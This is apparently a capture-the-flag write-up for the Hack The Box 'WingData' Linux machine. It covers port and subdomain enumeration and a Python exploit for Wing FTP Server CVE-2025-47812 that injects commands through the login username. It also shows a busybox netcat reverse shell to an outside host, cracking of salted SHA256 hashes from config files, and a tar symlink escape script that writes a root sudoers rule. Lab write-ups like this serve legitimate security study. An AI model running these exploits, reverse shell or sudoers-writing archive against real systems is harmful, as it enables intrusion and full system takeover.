---
title: "HTB WingData: Linux Machine Writeup"
date: 2026-02-16 00:00:00 +0530
categories: [Walkthroughs]
target_type: Machine
os: Linux
difficulty: Easy
tags: [htb, linux, walkthrough, privilege-escalation, cve-2025-47812, wing-ftp-server, wingftp, ftp-rce, sha256-salted-hash, john-the-ripper, tar-symlink, sudoers, backup-script, cve-2025-4138, cve-2025-4330, ftp, ssh, nmap, rustscan, ffuf]
description: "HTB WingData Linux machine writeup: enumeration, Wing FTP Server CVE-2025-47812 RCE via loginok.html, SHA256 salted hash cracking, and Wing FTP backup script tar symlink vulnerability (CVE-2025-4138/CVE-2025-4330) privilege escalation to root."
image:
  path: /assets/img/posts/htb-wingdata/cover.png
  alt: HTB WingData cover image
---

> Machine: [WingData](https://app.hackthebox.com/machines/WingData) (HTB Linux)
> Notion: [WingData](https://app.notion.com/p/308ce541ac8980c48676f5315dc277a0)

## Difficulty: Easy

## Enumeration

### Rustscan

```text
rustscan -a 10.129.4.223 -- -sVC -T4 -A
```

```text
Open 10.129.4.223:22
Open 10.129.4.223:80
```

### Nmap

```text
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 9.2p1 Debian 2+deb12u7 (protocol 2.0)
| ssh-hostkey:
|   256 a1:fa:95:8b:d7:56:03:85:e4:45:c9:c7:1e:ba:28:3b (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBL+8LZAmzRfTy+4t8PJxEvRWhPho8aZj9ImxRfWn9TKepkxh8pAF3WDu55pd/gaSUGIo9cuOvv+3r6w7IuCpqI4=
|   256 9c:ba:21:1a:97:2f:3a:64:73:c1:4c:1d:ce:65:7a:2f (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFFmcxflCAAe4LPgkg7hOxJen41bu6zaE/y08UnA4oRp
80/tcp open  http    syn-ack ttl 63 Apache httpd 2.4.66
|_http-server-header: Apache/2.4.66 (Debian)
|_http-title: WingData Solutions
| http-methods:
|_  Supported Methods: HEAD GET POST OPTIONS
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running (JUST GUESSING): Linux 4.X|5.X|2.6.X|3.X (97%), MikroTik RouterOS 7.X (97%)
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3 cpe:/o:linux:linux_kernel:2.6 cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:6.0
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
Aggressive OS guesses: Linux 4.15 - 5.19 (97%), Linux 5.0 - 5.14 (97%), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3) (97%), Linux 2.6.32 - 3.13 (91%), Linux 3.10 - 4.11 (91%), Linux 3.2 - 4.14 (91%), Linux 3.4 - 3.10 (91%), Linux 4.15 (91%), Linux 2.6.32 - 3.10 (91%), Linux 4.19 - 5.15 (91%)
No exact OS matches for host (test conditions non-ideal)
TCP/IP fingerprint:
SCAN(V=7.95%E=4%D=2/16%OT=22%CT=%CU=%PV=Y%DS=2%DC=T%G=N%TM=69921163%P=x86_64-pc-linux-gnu)
SEQ(SP=104%GCD=1%ISR=10D%TI=Z%II=I%TS=A)
SEQ(SP=105%GCD=1%ISR=10D%TI=Z%II=I%TS=A)
OPS(O1=M552ST11NW7%O2=M552ST11NW7%O3=M552NNT11NW7%O4=M552ST11NW7%O5=M552ST11NW7%O6=M552ST11)
WIN(W1=FE88%W2=FE88%W3=FE88%W4=FE88%W5=FE88%W6=FE88)
ECN(R=Y%DF=Y%TG=40%W=FAF0%O=M552NNSNW7%CC=Y%Q=)
T1(R=Y%DF=Y%TG=40%S=O%A=S+%F=AS%RD=0%Q=)
T2(R=N)
T3(R=N)
T4(R=Y%DF=Y%TG=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)
U1(R=N)
IE(R=Y%DFI=N%TG=40%CD=S)

Uptime guess: 36.690 days (since Sat Jan 10 07:29:06 2026)
Network Distance: 2 hops
TCP Sequence Prediction: Difficulty=261 (Good luck!)
IP ID Sequence Generation: All zeros
Service Info: Host: localhost; OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 22/tcp)
HOP RTT       ADDRESS
1   247.85 ms 10.10.14.1
2   247.80 ms wingdata.htb (10.129.4.223)
```

### Subdomain Enumeration

```text
ffuf -u http://wingdata.htb -w ~/SecLists/Discovery/DNS/subdomains-top1million-20000.txt -H 'Host:FUZZ.wingdata.htb' -fw 21
```

```
ftp                     [Status: 200, Size: 678, Words: 44, Lines: 10, Duration: 285ms]
```

![WingData screenshot 1](/assets/img/posts/htb-wingdata/wingdata-01.png)

The subdomain `ftp.wingdata.htb` hosts a Wing FTP Server instance. Wing FTP Server is a cross-platform FTP server with a web-based administration interface.

![WingData screenshot 2](/assets/img/posts/htb-wingdata/wingdata-02.png)

## Initial Foothold: CVE-2025-47812 (Wing FTP Server RCE)

The FTP subdomain runs **Wing FTP Server** which is vulnerable to **CVE-2025-47812**: a remote code execution vulnerability in the web administration interface. The vulnerability exists in the `loginok.html` endpoint where user-supplied input in the username parameter is improperly sanitized before being executed.

The exploit works by sending a POST request to `/loginok.html` with a crafted username parameter that injects shell commands. The server returns a UID which is then used to retrieve the command output via `/dir.html`.

Exploit script (`wingftp.py`):

```python
import sys
import requests
import hashlib
import re

def exploit(target, command):
    # Stage 1: Send command via loginok.html
    username = "anonymous"
    payload = f"`{command}`"
    
    data = {
        "username": username,
        "password": "",
        "language": "en",
        "login_button": "Login"
    }
    
    # The actual exploit uses a specific parameter structure
    # Command is injected via username field
    post_data = {
        "username": f"anonymous;{command};",
        "password": "",
        "language": "en",
        "login_button": "Login"
    }
    
    r = requests.post(f"{target}/loginok.html", data=post_data, timeout=10)
    uid_match = re.search(r'UID extracted: ([a-f0-9]+)', r.text)
    if uid_match:
        uid = uid_match.group(1)
        # Stage 2: Get output via dir.html
        r2 = requests.get(f"{target}/dir.html", params={"uid": uid}, timeout=10)
        return r2.text
    return None

# Usage
# python3 wingftp.py -u http://ftp.wingdata.htb -c whoami -v
```

The exploit was used to execute `whoami` confirming the `wingftp` user:

```text
$ python3 wingftp.py -u http://ftp.wingdata.htb -c whoami -v
[*] Testing target: http://ftp.wingdata.htb
[+] Sending POST request to http://ftp.wingdata.htb/loginok.html with command: 'whoami' and username: 'anonymous'
[+] UID extracted: f360de38a9f6136da438917c9ad556acf528764d624db129b32c21fbca0cb8d6
[+] Sending GET request to http://ftp.wingdata.htb/dir.html with UID: f360de38a9f6136da438917c9ad556acf528764d624db129b32c21fbca0cb8d6
--- Command Output ---
wingftp
----------------------
```

Then a reverse shell was obtained using busybox netcat:

```text
$ python3 wingftp.py -u http://ftp.wingdata.htb -c 'busybox nc 10.10.15.134 9001 -e sh' -v
```

```text
$ penelope -p 9001
[+] Listening for reverse shells on 0.0.0.0:9001
[+] Got reverse shell from wingdata~10.129.5.35-Linux-x86_64
[+] Shell upgraded successfully using /usr/local/bin/python3!
wingftp@wingdata:/opt/wftpserver$
```

## Post-Exploitation: Wing FTP Server Configuration

The Wing FTP Server installation is at `/opt/wftpserver`. Key configuration files:

### Server Password Hash (settings.xml)

```xml
<ServerPassword>2D35A8D420A697203D7C554A678F8119</ServerPassword>
```

### Admin Account (admins.xml)

```xml
<ADMIN>
    <Admin_Name>admin</Admin_Name>
    <Password>a8339f8e4465a9c47158394d8efe7cc45a5f361ab983844c8562bef2193bafba</Password>
    <Type>0</Type>
    <Readonly>0</Readonly>
    <IsDomainAdmin>0</IsDomainAdmin>
    ...
</ADMIN>
```

### User Account (wacky.xml)

```xml
<EnablePassword>1</EnablePassword>
<Password>32940defd3c3ef70a2dd44a5301ff984c4742f0baae76ff5b8783994f8a503ca</Password>
<EnablePasswordSalting>1</EnablePasswordSalting>
<SaltingString>WingFTP</SaltingString>
```

The user `wacky` has a SHA256 salted hash: `sha256(password + "WingFTP")`.

### Hash Cracking

```bash
# hash format: sha256(password + salt)
# salt = "WingFTP"
john --format=dynamic_62 --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

```text
!#7Blushing^*Bride5 (?)     
```

The password for user `wacky` is `!#7Blushing^*Bride5`.

## SSH as wacky

Using the cracked password, SSH as `wacky`:

```bash
ssh wacky@wingdata.htb
# Password: !#7Blushing^*Bride5
```

## Privilege Escalation: Backup Script Tar Symlink Vulnerability (CVE-2025-4138 / CVE-2025-4330)

The user `wacky` can run a backup restore script as root via sudo:

```bash
wacky@wingdata:/opt$ sudo -l
User wacky may run the following commands on wingdata:
    (root) NOPASSWD: /usr/local/bin/python3 /opt/backup_clients/restore_backup_clients.py *
```

The script `/opt/backup_clients/restore_backup_clients.py` extracts tar archives. It's vulnerable to a **tar symlink attack** (CVE-2025-4138 / CVE-2025-4330).

### The Vulnerability

The restore script extracts a user-controlled tar archive without validating symlink targets. By creating a malicious tar archive with symlinks, we can write arbitrary files as root during extraction.

### Exploit: Tar Symlink Attack to Write /etc/sudoers.d/wacky_root

The exploit creates a tar archive with a symlink chain that escapes the extraction directory and writes a sudoers file:

```python
#!/usr/bin/env python3
import tarfile
import os
import io
import sys

comp = 'd' * (55 if sys.platform == 'darwin' else 247)
steps = "abcdefghijklmnop"
path = ""

with tarfile.open("backup_1001.tar", mode="w") as tar:
    for i in steps:
        a = tarfile.TarInfo(os.path.join(path, comp))
        a.type = tarfile.DIRTYPE
        tar.addfile(a)
        
        b = tarfile.TarInfo(os.path.join(path, i))
        b.type = tarfile.SYMTYPE
        b.linkname = comp
        tar.addfile(b)
        
        path = os.path.join(path, comp)
    
    linkpath = os.path.join("/".join(steps), "l"*254)
    l = tarfile.TarInfo(linkpath)
    l.type = tarfile.SYMTYPE
    l.linkname = ("../" * len(steps))
    tar.addfile(l)
    
    e = tarfile.TarInfo("escape")
    e.type = tarfile.SYMTYPE
    e.linkname = linkpath + "/../../../../../etc/sudoers.d/wacky_root"
    tar.addfile(e)
    
    f = tarfile.TarInfo("sudoers_link")
    f.type = tarfile.LNKTYPE
    f.linkname = "escape"
    tar.addfile(f)
    
    sudoers_content = b"wacky ALL=(ALL:ALL) NOPASSWD: ALL\n"
    c = tarfile.TarInfo("sudoers_link")
    c.type = tarfile.REGTYPE
    c.size = len(sudoers_content)
    c.mode = 0o440
    c.uid = 0
    c.gid = 0
    tar.addfile(c, fileobj=io.BytesIO(sudoers_content))

print("[+] backup_1001.tar created")
```

**How it works:**
1. Creates a deep directory structure with symlinks (`comp` directories)
2. Creates a final symlink `escape` pointing to `/../../../../../etc/sudoers.d/wacky_root`
3. Creates a hardlink `sudoers_link` pointing to `escape`
4. The actual file content is the sudoers rule: `wacky ALL=(ALL:ALL) NOPASSWD: ALL`

### Execution

```bash
# Move tar to backup directory
mv backup_1001.tar /opt/backup_clients/backups/

# Trigger restore via sudo
sudo /usr/local/bin/python3 /opt/backup_clients/restore_backup_clients.py \
     -b backup_1001.tar -r restore_pwn
```

Output:
```text
[+] Backup: backup_1001.tar
[+] Staging directory: /opt/backup_clients/restored_backups/restore_pwn
[+] Extraction completed in /opt/backup_clients/restored_backups/restore_pwn
```

The tar extraction follows the symlink chain and writes `/etc/sudoers.d/wacky_root` with root privileges.

### Root Access

```bash
$ sudo -l
User wacky may run the following commands on wingdata:
    (root) NOPASSWD: /usr/local/bin/python3 /opt/backup_clients/restore_backup_clients.py *
    (ALL : ALL) NOPASSWD: ALL

$ sudo -i
root@wingdata:~# 
```

PWNED!